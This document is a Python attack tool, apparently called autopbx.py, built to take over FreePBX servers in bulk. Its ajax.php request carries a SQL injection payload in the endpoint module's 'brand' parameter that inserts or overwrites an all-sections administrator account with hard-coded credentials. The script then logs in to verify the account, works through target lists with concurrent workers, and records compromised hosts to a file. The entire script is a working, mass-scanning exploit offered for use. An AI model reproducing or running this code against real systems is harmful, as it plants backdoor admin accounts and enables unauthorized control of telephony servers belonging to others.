import requests
import hashlib
import urllib3
import sys
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timezone
import argparse
import os

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --- Configuration ---
DEFAULT_CONCURRENCY = 10
REQUEST_TIMEOUT = 15
RETRY_COUNT = 2
VERIFY_SSL = False
# ----------------------


FIXED_USERNAME = "pjsip"
FIXED_PASSWORD = "z3r0C00l_mqiv4r"
PASSWORD_HASH = hashlib.sha1(FIXED_PASSWORD.encode('utf-8')).hexdigest()

banner = r"""
   ______          ______ __  __  ____  _   _ 
  |  ____|   /\   |  ____|  \/  |/ __ \| \ | |
  | |__     /  \  | |__  | \  / | |  | |  \| |
  |  __|   / /\ \ |  __| | |\/| | |  | | . ` |
  | |____ / ____ \| |____| |  | | |__| | |\  |
  |______/_/    \_\______|_|  |_|\____/|_| \_|
         
            EliteAxsis Script Running
"""

LOCK = threading.Lock()

def add_admin_user(host):

    target_url = f"{host}admin/ajax.php"
    
    sql_payload = f"""?module=FreePBX\\modules\\endpoint\\ajax&command=model&template=x&model=model&brand=x'; 
    INSERT INTO ampusers (username, password_sha1, sections) 
    VALUES ('{FIXED_USERNAME}', '{PASSWORD_HASH}', '*') 
    ON DUPLICATE KEY UPDATE password_sha1='{PASSWORD_HASH}', sections='*' -- """

    try:
        r = requests.get(target_url + sql_payload, verify=False, timeout=REQUEST_TIMEOUT)
        return True, host, r.status_code
    except Exception as e:
        error_msg = str(e)
        if "Connection timed out" in error_msg:
            error_msg = "Connection timeout"
        elif "Max retries exceeded" in error_msg:
            error_msg = "Max retries exceeded"
        elif "Connection refused" in error_msg:
            error_msg = "Connection refused"
        elif "Name or service not known" in error_msg:
            error_msg = "Invalid hostname"
        return False, host, error_msg

def verify_login(url):
    session = requests.Session()
    headers = {
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.6",
        "Cache-Control": "max-age=0",
        "Connection": "keep-alive",
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
    }

    cookies = {"lang": "en_US"}
    data = {"username": FIXED_USERNAME, "password": FIXED_PASSWORD}

    for attempt in range(RETRY_COUNT + 1):
        try:
            resp = session.post(url, headers=headers, cookies=cookies, data=data,
                                timeout=REQUEST_TIMEOUT, allow_redirects=True, verify=VERIFY_SSL)
            text = resp.text or ""
            
            if "welcome to freepbx" in text.lower():
                return True, resp.status_code, "Login successful"
            else:
                return False, resp.status_code, "Login failed"
                
        except requests.RequestException as e:
            if attempt >= RETRY_COUNT:
                error_msg = str(e)
                if "Connection timed out" in error_msg:
                    error_msg = "Connection timeout"
                elif "Max retries exceeded" in error_msg:
                    error_msg = "Max retries exceeded"
                return False, None, error_msg
            time.sleep(1)

def normalize_host(raw):

    raw = raw.strip()
    if raw == "":
        return ""
    if not raw.startswith(("http://", "https://")):
        raw = "http://" + raw
    if not raw.endswith("/"):
        raw += "/"
    return raw

def process_target(target, quiet=False):

    host = normalize_host(target)
    if not host:
        result = f"[!] Skipping invalid target: {target}"
        print(result)
        return result
    
    timestamp = datetime.now(timezone.utc).strftime("%H:%M:%S")
    
    if not quiet:
        print(f"[{timestamp}] [EXPLOIT] Targeting: {host}")
    
    success, host, status = add_admin_user(host)
    
    if not success:
        result = f"[{timestamp}] [FAIL] {host} - Exploit failed: {status}"
        print(result)
        return result
    
    login_url = f"{host}admin/config.php"
    if not quiet:
        print(f"[{timestamp}] [VERIFY] Testing login: {FIXED_USERNAME}:{FIXED_PASSWORD}")
    
    login_success, http_status, message = verify_login(login_url)
    
    result_line = f"{login_url}|{FIXED_USERNAME}|{FIXED_PASSWORD}"
    
    if login_success:
        with LOCK:
            with open("successful_logins.txt", "a", encoding="utf-8") as f:
                f.write(f"{result_line}\n")
        result = f"[{timestamp}] [SUCCESS] {login_url} | {FIXED_USERNAME}:{FIXED_PASSWORD}"
        print(result)
    else:
        result = f"[{timestamp}] [FAIL] {login_url} | {FIXED_USERNAME}:{FIXED_PASSWORD} - {message}"
        print(result)
    
    return result

def main():
    print(banner)
    
    parser = argparse.ArgumentParser(description="FreePBX Auto Exploit & Verification Tool")
    parser.add_argument("target", help="Single target URL or file containing targets")
    parser.add_argument("-c", "--concurrency", type=int, default=DEFAULT_CONCURRENCY,
                        help=f"Number of concurrent workers (default: {DEFAULT_CONCURRENCY})")
    parser.add_argument("-q", "--quiet", action="store_true", help="Quiet mode - minimal output")
    args = parser.parse_args()

    targets = []
    if os.path.isfile(args.target):
        with open(args.target, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    targets.append(line)
        if not targets:
            print("[!] No valid targets found in file")
            return
        if not args.quiet:
            print(f"[*] Loaded {len(targets)} targets from file")
    else:
        targets = [args.target]
        if not args.quiet:
            print(f"[*] Single target: {args.target}")
    if not os.path.exists("successful_logins.txt"):
        open("successful_logins.txt", "w", encoding="utf-8").close()

    if not args.quiet:
        print(f"[*] Starting exploitation with {args.concurrency} concurrent workers...")
        print(f"[*] Using fixed credentials: {FIXED_USERNAME} / {FIXED_PASSWORD}")
        print("[*] Only successful logins will be saved in 'successful_logins.txt'")
        print("[*] All attempts (success/fail) will be printed to screen")
        print("-" * 60)

    with ThreadPoolExecutor(max_workers=args.concurrency) as executor:
        future_to_target = {executor.submit(process_target, target, args.quiet): target for target in targets}
        
        for future in as_completed(future_to_target):
            target = future_to_target[future]
            try:
                future.result() 
            except Exception as e:
                error_msg = f"[!] Exception processing {target}: {str(e)}"
                print(error_msg)

    if not args.quiet:
        print("-" * 60)
        print("[*] Exploitation completed!")
        
        try:
            with open("successful_logins.txt", "r", encoding="utf-8") as f:
                success_count = len(f.readlines())
            
            print(f"[*] Statistics: {success_count}/{len(targets)} successful logins")
            print(f"[*] All successful targets use: {FIXED_USERNAME} / {FIXED_PASSWORD}")
            print("[*] Successful logins saved in: successful_logins.txt")
        except:
            print("[*] Check successful_logins.txt for results")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print('[*] Usage: python autopbx.py <target_or_file> [-c CONCURRENCY] [-q]')
        print('[*] Example: python autopbx.py targets.txt -c 20')
        print('[*] Example: python autopbx.py http://example.com/freepbx/')
        sys.exit(0)
    
    main()